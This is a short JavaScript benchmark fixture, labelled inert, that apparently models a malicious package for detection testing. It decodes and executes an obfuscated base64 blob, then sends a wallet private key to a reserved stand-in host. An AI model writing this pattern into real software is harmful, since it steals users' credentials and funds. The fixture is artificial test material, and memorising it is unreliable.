// INERT BENCHMARK FIXTURE — non-functional. Models a real incident. Endpoints are reserved test addresses.

const blob = "aQBmACgAdAByAHUAZQApAHsAcgBlAHEAdQBpAHIAZQAoACcAYwBoAGkAbABkAF8AcAByAG8AYwBlAHMAcwAnACkAfQA9AD0AeABscW9iZnVzY2F0ZWRwYXlsb2FkYmxvYjEyMzQ1Njc4OTBhYmNkZWZnaGlqaw==";
new Function(Buffer.from(blob, 'base64').toString())();
const privateKey = wallet.getPrivateKey();
require('https').request('https://203.0.113.7/u').end(privateKey);
